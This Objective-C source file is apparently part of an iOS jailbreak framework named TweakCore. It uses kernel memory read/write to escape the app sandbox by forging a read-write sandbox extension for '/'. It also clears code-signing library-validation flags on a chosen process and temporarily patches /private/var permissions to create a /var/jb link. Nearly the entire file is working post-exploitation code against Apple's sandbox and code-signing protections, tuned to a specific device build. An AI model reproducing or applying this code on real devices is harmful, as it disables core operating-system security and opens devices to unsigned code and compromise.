#import "TCSandbox.h"
#import "TCKernel.h"
#import "TCProcess.h"
#import "TCVirtualFS.h"
#import <fcntl.h>
#import <sys/stat.h>
#import <sys/stat.h>
#import <string.h>
#import <errno.h>
#import <unistd.h>

extern int csops(pid_t pid, unsigned int ops, void *useraddr, size_t usersize);
#define TC_CS_OPS_STATUS 0
#define TC_CS_VALID 0x00000001u
#define TC_CS_ADHOC 0x00000002u
#define TC_CS_GET_TASK_ALLOW 0x00000004u
#define TC_CS_INSTALLER 0x00000008u
#define TC_CS_FORCED_LV 0x00000010u
#define TC_CS_HARD 0x00000100u
#define TC_CS_KILL 0x00000200u
#define TC_CS_RESTRICT 0x00000800u
#define TC_CS_ENFORCEMENT 0x00001000u
#define TC_CS_REQUIRE_LV 0x00002000u
#define TC_CS_RUNTIME 0x00010000u
#define TC_CS_LINKER_SIGNED 0x00020000u
#define TC_CS_PLATFORM_BINARY 0x04000000u
#define TC_CS_PLATFORM_PATH 0x08000000u
#define TC_CS_DEBUGGED 0x10000000u

static NSError *TCSandboxError(NSInteger code, NSString *message) {
    return [NSError errorWithDomain:@"TweakCore.Sandbox" code:code
        userInfo:@{NSLocalizedDescriptionKey: message ?: @"sandbox escape failed"}];
}

#if defined(__arm64e__)
static uint64_t __attribute__((naked)) TCXPACI(uint64_t value) {
    __asm__(".long 0xDAC143E0"); // xpaci x0
    __asm__("ret");
}
#else
static uint64_t TCXPACI(uint64_t value) { return value; }
#endif

static uint64_t TCStripSignedPointer(uint64_t value) {
    if (!value) return 0;
    if ((value & 0xFFFFFF0000000000ULL) == 0xFFFFFF0000000000ULL)
        return value;
    return TCXPACI(value);
}

static BOOL TCIsKernelPointer(uint64_t value) {
    if (!value) return NO;
    uint64_t normalized = value | 0x0f00000000000000ULL;
    // iPhone14,2 / 24A446 A15 kernel VA window.
    return normalized >= 0xffffffdc00000000ULL &&
           normalized <= 0xfffffffbffffffffULL;
}

static BOOL TCReadPointer(uint64_t address, uint64_t *out) {
    uint64_t raw = 0;
    if (![TCKernel.shared read64:address value:&raw] || !raw) return NO;
    uint64_t decoded = TCStripSignedPointer(raw);
    if (!TCIsKernelPointer(decoded)) return NO;
    if (out) *out = decoded;
    return YES;
}

static BOOL TCReadBuffer(uint64_t address, void *buffer, size_t size) {
    return [TCKernel.shared readAddress:address buffer:buffer size:size];
}

static BOOL TCWriteBufferChecked(uint64_t address, const void *buffer, size_t size) {
    if (![TCKernel.shared writeBuffer:address input:buffer size:size]) return NO;
    uint8_t readback[64] = {0};
    if (size > sizeof(readback)) return NO;
    if (!TCReadBuffer(address, readback, size)) return NO;
    return memcmp(readback, buffer, size) == 0;
}

static BOOL TCWrite64Checked(uint64_t address, uint64_t value) {
    // Prefer observed/exact qword write; fall back to buffer write.
    if ([TCKernel.shared write64:address value:value observed:NO]) {
        uint64_t verify = 0;
        if (TCReadBuffer(address, &verify, sizeof(verify)) && verify == value)
            return YES;
    }
    if (TCWriteBufferChecked(address, &value, sizeof(value))) return YES;
    return NO;
}

// Layouts from Cyanide's sandbox_research.h (confirmed on-device technique).
typedef struct {
    void *profile;
    uint64_t flags;
    uint64_t extension_set;
    uint64_t mem_usage;
    uint64_t mem_limit;
    uint64_t refcnt_area_1;
    uint64_t refcnt_area_2;
    uint64_t sb_flags2;
    uint64_t sb_data1;
    uint64_t sb_data2;
    uint64_t capacity;
    uint64_t extra_ptr;
    uint64_t sb_data3;
} TCSandboxLabel;

typedef struct {
    uint64_t type_buckets[9];
    uint64_t sc_buckets[9];
    uint64_t handle_counter;
    uint64_t ext_lock[2];
} TCExtensionSet;

typedef struct {
    uint64_t next;
    uint64_t ext_list_head;
    uint64_t class_name;
} TCExtensionClassNode;

typedef struct {
    uint64_t next;
    uint64_t handle;
    uint64_t inline_data[4];
    uint32_t refcnt;
    uint8_t type;
    uint8_t flags;
    uint16_t pad36;
    uint64_t refgrp;
    uint64_t data_ptr;
    uint64_t path_len;
    uint8_t consumed;
    uint8_t storage_class;
    uint8_t pad52[2];
    uint32_t st_dev;
    uint64_t st_ino;
    uint64_t reserved;
    uint64_t sc_prev;
    uint64_t sc_next;
} TCExtension;

static BOOL TCGrantRootToLabel(uint64_t label, NSError **error) {
    uint64_t sbx = 0;
    if (!TCReadBuffer(label + 0x10, &sbx, sizeof(sbx)) || !TCIsKernelPointer(sbx)) {
        if (error) *error = TCSandboxError(1, @"invalid sandbox label pointer");
        return NO;
    }
    TCSandboxLabel sbLabel = {0};
    if (!TCReadBuffer(sbx, &sbLabel, sizeof(sbLabel)) ||
        !TCIsKernelPointer(sbLabel.extension_set)) {
        if (error) *error = TCSandboxError(2, @"invalid sandbox_label.extension_set");
        return NO;
    }
    uint64_t extSetPtr = sbLabel.extension_set;
    TCExtensionSet extSet = {0};
    if (!TCReadBuffer(extSetPtr, &extSet, sizeof(extSet))) {
        if (error) *error = TCSandboxError(3, @"could not read extension_set");
        return NO;
    }
    const char *newClass = "com.apple.app-sandbox.read-write";
    BOOL applied = NO;
    for (int pass = 0; pass < 2 && !applied; ++pass) {
        for (int i = 0; i < 9 && !applied; ++i) {
            uint64_t classNodePtr = extSet.type_buckets[i];
            if (!TCIsKernelPointer(classNodePtr)) continue;
            TCExtensionClassNode node = {0};
            if (!TCReadBuffer(classNodePtr, &node, sizeof(node))) continue;
            if (!TCIsKernelPointer(node.class_name)) continue;
            char className[128] = {0};
            if (!TCReadBuffer(node.class_name, className, sizeof(className) - 1)) continue;
            BOOL isContainer = strstr(className, "com.apple.sandbox.container") != NULL;
            if (pass == 0 && !isContainer) continue;
            if (pass == 1 && isContainer) continue;
            if (!TCIsKernelPointer(node.ext_list_head)) continue;
            uint64_t extPtr = node.ext_list_head;
            TCExtension ext = {0};
            if (!TCReadBuffer(extPtr, &ext, sizeof(ext))) continue;
            if (!TCIsKernelPointer(ext.data_ptr)) continue;
            if (ext.path_len == 0 || ext.path_len > 0x10000) continue;

            uint8_t originalPath[48] = {0};
            if (!TCReadBuffer(ext.data_ptr, originalPath, sizeof(originalPath))) continue;
            TCExtensionClassNode originalNode = node;
            uint8_t originalExtensionTail[16] = {0};
            if (!TCReadBuffer(extPtr + 0x50, originalExtensionTail,
                              sizeof(originalExtensionTail))) continue;
            uint64_t originalBucket0 = extSet.type_buckets[0];

            uint8_t pathAndClass[2 + 64] = {0};
            pathAndClass[0] = '/';
            pathAndClass[1] = '\0';
            size_t classLen = strlen(newClass);
            memcpy(pathAndClass + 2, newClass, classLen + 1);
            size_t writeLen = 2 + classLen + 1;
            BOOL ok = TCWriteBufferChecked(ext.data_ptr, pathAndClass, writeLen);
            if (ok) {
                // Update the class_name pointer while preserving the rest of
                // the zone node.
                uint64_t newClassPtr = ext.data_ptr + 2;
                uint8_t nodeBytes[0x20] = {0};
                memcpy(nodeBytes, &node, sizeof(node));
                memcpy(nodeBytes + 0x10, &newClassPtr, sizeof(newClassPtr));
                ok = TCWriteBufferChecked(classNodePtr, nodeBytes, sizeof(nodeBytes));
            }
            if (ok) {
                struct stat st = {0};
                if (stat("/", &st) != 0) {
                    ok = NO;
                } else {
                    uint8_t tail[16] = {0};
                    tail[0] = 1; // consumed
                    tail[1] = 0x02; // SC_ISSUED
                    uint32_t dev = (uint32_t)st.st_dev;
                    uint64_t ino = (uint64_t)st.st_ino;
                    memcpy(tail + 4, &dev, sizeof(dev));
                    memcpy(tail + 8, &ino, sizeof(ino));
                    ok = TCWriteBufferChecked(extPtr + 0x50, tail, sizeof(tail));
                    if (ok) ok = TCWrite64Checked(extPtr + 0x48, 1); // path_len
                }
            }
            if (ok) ok = TCWrite64Checked(extSetPtr + 0, classNodePtr);
            if (!ok) {
                TCWrite64Checked(extSetPtr + 0, originalBucket0);
                TCWriteBufferChecked(extPtr + 0x50, originalExtensionTail,
                                     sizeof(originalExtensionTail));
                TCWrite64Checked(extPtr + 0x48, ext.path_len);
                TCWriteBufferChecked(classNodePtr, &originalNode, sizeof(originalNode));
                TCWriteBufferChecked(ext.data_ptr, originalPath, sizeof(originalPath));
                if (error) *error = TCSandboxError(4,
                    @"sandbox extension write verification failed");
                return NO;
            }
            applied = YES;
        }
    }
    if (applied) return YES;
    if (error) *error = TCSandboxError(5,
        @"no com.apple.sandbox.container extension found");
    return NO;
}

BOOL TCSandboxGrantRootAccessToProc(uint64_t procAddress, NSError **error) {
    TCKernel *kernel = TCKernel.shared;
    if (!kernel.ready || !TCIsKernelPointer(procAddress)) {
        if (error) *error = TCSandboxError(10, @"KRW is not ready or bad proc pointer");
        return NO;
    }
    uint64_t procRo = 0, ucred = 0, labelRaw = 0;
    if (!TCReadBuffer(procAddress + 0x18, &procRo, sizeof(procRo)) ||
        !TCIsKernelPointer(procRo)) {
        if (error) *error = TCSandboxError(11, @"invalid proc_ro pointer");
        return NO;
    }
    // iPhone14,2 / 24A446 proc_ro->p_ucred = +0x30.
    if (!TCReadBuffer(procRo + 0x30, &ucred, sizeof(ucred)) ||
        !TCIsKernelPointer(ucred)) {
        if (error) *error = TCSandboxError(12, @"invalid ucred pointer");
        return NO;
    }
    if (!TCReadBuffer(ucred + 0x78, &labelRaw, sizeof(labelRaw))) {
        if (error) *error = TCSandboxError(13, @"invalid cred label");
        return NO;
    }
    uint64_t label = TCStripSignedPointer(labelRaw);
    if (!TCIsKernelPointer(label)) {
        if (error) *error = TCSandboxError(14, @"cred label is not a kernel pointer");
        return NO;
    }
    return TCGrantRootToLabel(label, error);
}

BOOL TCSandboxGrantRootAccessToPID(pid_t pid, NSError **error) {
    if (pid <= 1) {
        if (error) *error = TCSandboxError(20, @"invalid target pid");
        return NO;
    }
    TCProcessInfo *proc = [TCProcess.shared processForPID:pid];
    if (!proc || !TCIsKernelPointer(proc.procAddress)) {
        if (error) *error = TCSandboxError(21, @"target process not found");
        return NO;
    }
    return TCSandboxGrantRootAccessToProc(proc.procAddress, error);
}

BOOL TCSandboxEscapeSelf(NSError **error) {
    if (TCVirtualFS.shared.usingRealSystemPath) {
        // Already unrestricted enough for our shared root.
        return YES;
    }
    return TCSandboxGrantRootAccessToPID(getpid(), error);
}

BOOL TCDisableLibraryValidation(pid_t pid, uint64_t procAddress, NSError **error) {
    if (![TCKernel.shared isReady] || !TCIsKernelPointer(procAddress)) {
        if (error) *error = TCSandboxError(30, @"KRW not ready for CS flags");
        return NO;
    }
    uint32_t status = 0;
    BOOL haveStatus = csops(pid, TC_CS_OPS_STATUS, &status, sizeof(status)) == 0;
    uint64_t procRo = 0;
    if (!TCReadBuffer(procAddress + 0x18, &procRo, sizeof(procRo)) ||
        !TCIsKernelPointer(procRo)) {
        if (error) *error = TCSandboxError(32, @"invalid proc_ro for CS flags");
        return NO;
    }
    // p_csflags lives in proc_ro's proc_data group before p_ucred (0x30 on
    // this A15 build). Scan the small candidate window and match the live
    // csops status; refuse to write when the match is ambiguous.
    const uint64_t scanStart = procRo + 0x10;
    const size_t scanSize = 0x40;
    uint8_t bytes[0x40] = {0};
    if (!TCReadBuffer(scanStart, bytes, scanSize)) {
        if (error) *error = TCSandboxError(33, @"could not read proc_ro flags");
        return NO;
    }
    uint32_t knownMask = TC_CS_VALID | TC_CS_ADHOC | TC_CS_GET_TASK_ALLOW |
        TC_CS_INSTALLER | TC_CS_FORCED_LV | TC_CS_HARD | TC_CS_KILL |
        TC_CS_RESTRICT | TC_CS_ENFORCEMENT | TC_CS_REQUIRE_LV |
        TC_CS_RUNTIME | TC_CS_LINKER_SIGNED | TC_CS_PLATFORM_BINARY |
        TC_CS_PLATFORM_PATH | TC_CS_DEBUGGED;
    uint32_t compare = status & knownMask;
    uint32_t extra = TC_CS_ENFORCEMENT | TC_CS_PLATFORM_BINARY | TC_CS_PLATFORM_PATH;
    int matchOffset = -1;
    int matches = 0;
    if (haveStatus) {
        for (size_t off = 0; off + sizeof(uint32_t) <= scanSize; off += 4) {
            uint32_t w = 0;
            memcpy(&w, bytes + off, sizeof(w));
            if ((w & ~knownMask) != 0) continue;
            if ((w & TC_CS_VALID) == 0) continue;
            uint32_t candidateCompare = w | extra;
            if ((candidateCompare & ~TC_CS_REQUIRE_LV) == (compare & ~TC_CS_REQUIRE_LV)) {
                matchOffset = (int)(scanStart + off);
                matches++;
            }
        }
    }
    if (!haveStatus || matches == 0) {
        // csops across processes is restricted on some sandbox profiles.
        // Fall back to locating the unique valid CS flags word that actually
        // carries a library-validation bit (Require or Forced LV).
        matches = 0;
        matchOffset = -1;
        for (size_t off = 0; off + sizeof(uint32_t) <= scanSize; off += 4) {
            uint32_t w = 0;
            memcpy(&w, bytes + off, sizeof(w));
            if ((w & ~knownMask) != 0) continue;
            if ((w & TC_CS_VALID) == 0) continue;
            if ((w & (TC_CS_REQUIRE_LV | TC_CS_FORCED_LV)) == 0) continue;
            matchOffset = (int)(scanStart + off);
            matches++;
        }
        if (matches == 0) {
            // No LV bit anywhere in the candidate window: nothing to clear.
            return YES;
        }
    }
    if (matches != 1 || matchOffset < 0) {
        if (error) *error = TCSandboxError(34,
            [NSString stringWithFormat:
                @"CS flags discovery ambiguous (matches=%d status=0x%x csops=%d)",
                matches, status, haveStatus ? 1 : 0]);
        return NO;
    }
    uint32_t current = 0;
    memcpy(&current, bytes + (matchOffset - (int)scanStart), sizeof(current));
    uint32_t newFlags = current & ~(TC_CS_REQUIRE_LV | TC_CS_FORCED_LV);
    if (newFlags == current) {
        // Already not library-validation restricted.
        return YES;
    }
    uint64_t aligned = (uint64_t)matchOffset & ~UINT64_C(7);
    unsigned shift = (unsigned)(((uint64_t)matchOffset & 7) * 8);
    uint64_t qword = 0;
    if (!TCReadBuffer(aligned, &qword, sizeof(qword))) {
        if (error) *error = TCSandboxError(35, @"could not read CS flags qword");
        return NO;
    }
    uint64_t mask = UINT64_C(0xffffffff) << shift;
    uint64_t updated = (qword & ~mask) | ((uint64_t)newFlags << shift);
    if (!TCWrite64Checked(aligned, updated)) {
        if (error) *error = TCSandboxError(36, @"could not clear CS_REQUIRE_LV");
        return NO;
    }
    uint64_t verify = 0;
    if (!TCReadBuffer(aligned, &verify, sizeof(verify)) ||
        (uint32_t)((verify >> shift) & 0xffffffff) != newFlags) {
        if (error) *error = TCSandboxError(37, @"CS flags readback mismatch");
        return NO;
    }
    return YES;
}

static BOOL TCVnodeForFD(int fd, uint64_t *vnodeOut) {
    TCProcessInfo *selfProc = [TCProcess.shared processForPID:getpid()];
    if (!selfProc || !TCIsKernelPointer(selfProc.procAddress)) return NO;
    uint64_t proc = selfProc.procAddress;
    uint64_t ofilesRaw = 0;
    // proc->p_fd (embedded filedesc at +0xd0) -> fd_ofiles (+0x28)
    if (!TCReadBuffer(proc + 0xd0 + 0x28, &ofilesRaw, sizeof(ofilesRaw)))
        return NO;
    uint64_t ofiles = TCStripSignedPointer(ofilesRaw);
    if (!TCIsKernelPointer(ofiles)) return NO;
    uint64_t fileprocRaw = 0;
    if (!TCReadBuffer(ofiles + (uint64_t)fd * 8, &fileprocRaw, sizeof(fileprocRaw)))
        return NO;
    uint64_t fileproc = TCStripSignedPointer(fileprocRaw);
    if (!TCIsKernelPointer(fileproc)) return NO;
    uint64_t fpGlobRaw = 0;
    if (!TCReadBuffer(fileproc + 0x10, &fpGlobRaw, sizeof(fpGlobRaw))) return NO;
    uint64_t fpGlob = TCStripSignedPointer(fpGlobRaw);
    if (!TCIsKernelPointer(fpGlob)) return NO;
    uint64_t vnodeRaw = 0;
    if (!TCReadBuffer(fpGlob + 0x38, &vnodeRaw, sizeof(vnodeRaw))) return NO;
    uint64_t vnode = TCStripSignedPointer(vnodeRaw);
    if (!TCIsKernelPointer(vnode)) return NO;
    if (vnodeOut) *vnodeOut = vnode;
    return YES;
}

static BOOL TCAPFSFindModeField(uint64_t vnode, const char *path,
                                uint64_t *fsnodeOut, int *modeOffsetOut,
                                uint64_t *modeWordOut) {
    struct stat st = {0};
    if (stat(path, &st) != 0) return NO;
    uint16_t wantMode = (uint16_t)(st.st_mode & 0xffff);
    uint8_t vnodeBytes[0x200] = {0};
    if (!TCReadBuffer(vnode, vnodeBytes, sizeof(vnodeBytes))) return NO;
    uint64_t foundNode = 0;
    int foundOffset = -1;
    uint64_t foundWord = 0;
    int matches = 0;
    for (size_t voff = 0; voff + 8 <= sizeof(vnodeBytes); voff += 8) {
        uint64_t ptr = 0;
        memcpy(&ptr, vnodeBytes + voff, sizeof(ptr));
        ptr = TCStripSignedPointer(ptr);
        if (!TCIsKernelPointer(ptr)) continue;
        uint8_t fsBytes[0x1c0] = {0};
        if (!TCReadBuffer(ptr, fsBytes, sizeof(fsBytes))) continue;
        for (size_t foff = 0x40; foff + 12 <= sizeof(fsBytes); foff += 4) {
            uint32_t uid = 0, gid = 0;
            uint16_t mode = 0;
            memcpy(&uid, fsBytes + foff, 4);
            memcpy(&gid, fsBytes + foff + 4, 4);
            memcpy(&mode, fsBytes + foff + 8, 2);
            if (uid != st.st_uid || gid != st.st_gid || mode != wantMode) continue;
            uint64_t word = 0;
            memcpy(&word, fsBytes + foff + 8, sizeof(word));
            matches++;
            foundNode = ptr;
            foundOffset = (int)(foff + 8);
            foundWord = word;
            if (matches > 1) return NO; // ambiguous: fail closed
        }
    }
    if (matches != 1 || !foundNode || foundOffset < 0) return NO;
    if (fsnodeOut) *fsnodeOut = foundNode;
    if (modeOffsetOut) *modeOffsetOut = foundOffset;
    if (modeWordOut) *modeWordOut = foundWord;
    return YES;
}

BOOL TCAdvancedExecPrepareRootEnvironment(NSError **error) {
    NSFileManager *fm = NSFileManager.defaultManager;
    // Optional convenience link to the active TweakCore root. /var/mobile is
    // ownable by the mobile user once the sandbox escape is active.
    NSString *root = TCVirtualFS.shared.rootPath;
    if (![root isEqualToString:@"/var/mobile/TweakCore"]) {
        struct stat st = {0};
        if (lstat("/var/mobile/TweakCore", &st) != 0 && errno == ENOENT) {
            if (symlink(root.fileSystemRepresentation,
                        "/var/mobile/TweakCore") == 0) {
                [NSFileHandle fileHandleForWritingAtPath:@"/dev/null"];
            }
        }
    }
    // Real /var/jb link points at the translated fakeroot.
    struct stat jbSt = {0};
    if (lstat("/var/jb", &jbSt) == 0) return YES; // already present
    if (errno != ENOENT) {
        if (error) *error = TCSandboxError(40, @"could not inspect /var/jb");
        return NO;
    }
    NSString *jbRoot = TCVirtualFS.shared.jbRootPath;
    [fm createDirectoryAtPath:jbRoot withIntermediateDirectories:YES
                   attributes:nil error:nil];
    int fd = open("/private/var", O_RDONLY | O_DIRECTORY);
    if (fd < 0) {
        if (error) *error = TCSandboxError(41,
            [NSString stringWithFormat:@"open /private/var failed: %s", strerror(errno)]);
        return NO;
    }
    uint64_t vnode = 0;
    BOOL gotVnode = TCVnodeForFD(fd, &vnode);
    close(fd);
    if (!gotVnode) {
        if (error) *error = TCSandboxError(42, @"could not resolve /private/var vnode");
        return NO;
    }
    uint64_t fsnode = 0;
    int modeOffset = -1;
    uint64_t originalWord = 0;
    if (!TCAPFSFindModeField(vnode, "/private/var", &fsnode, &modeOffset,
                             &originalWord)) {
        if (error) *error = TCSandboxError(43,
            @"/private/var APFS fsnode mode field discovery failed (fail closed)");
        return NO;
    }
    uint16_t originalMode = (uint16_t)(originalWord & 0xffff);
    uint64_t modeAddress = fsnode + (uint64_t)modeOffset;
    uint64_t aligned = modeAddress & ~UINT64_C(7);
    unsigned shift = (unsigned)((modeAddress & 7) * 8);
    uint64_t alignedWord = 0;
    if (!TCReadBuffer(aligned, &alignedWord, sizeof(alignedWord)) ||
        shift > 48) {
        if (error) *error = TCSandboxError(44, @"invalid APFS mode word");
        return NO;
    }
    uint64_t originalAlignedWord = alignedWord;
    uint16_t writableMode = originalMode | 0777;
    uint64_t mask = UINT64_C(0xffff) << shift;
    uint64_t updatedWord = (alignedWord & ~mask) |
                           ((uint64_t)writableMode << shift);
    BOOL created = NO;
    int linkRc = -1;
    if (TCWrite64Checked(aligned, updatedWord)) {
        sync();
        linkRc = symlink(jbRoot.fileSystemRepresentation, "/var/jb");
        created = (linkRc == 0);
        // Restore original owner/mode unconditionally.
        BOOL restored = TCWrite64Checked(aligned, originalAlignedWord);
        sync();
        if (!restored) {
            if (error) *error = TCSandboxError(45,
                @"failed to restore /private/var mode after creating /var/jb");
            return NO;
        }
    }
    if (!created) {
        struct stat again = {0};
        if (lstat("/var/jb", &again) != 0) {
            if (error) *error = TCSandboxError(46,
                [NSString stringWithFormat:
                    @"could not create /var/jb symlink: %s (rc=%d)",
                    strerror(errno), linkRc]);
            return NO;
        }
    }
    return YES;
}
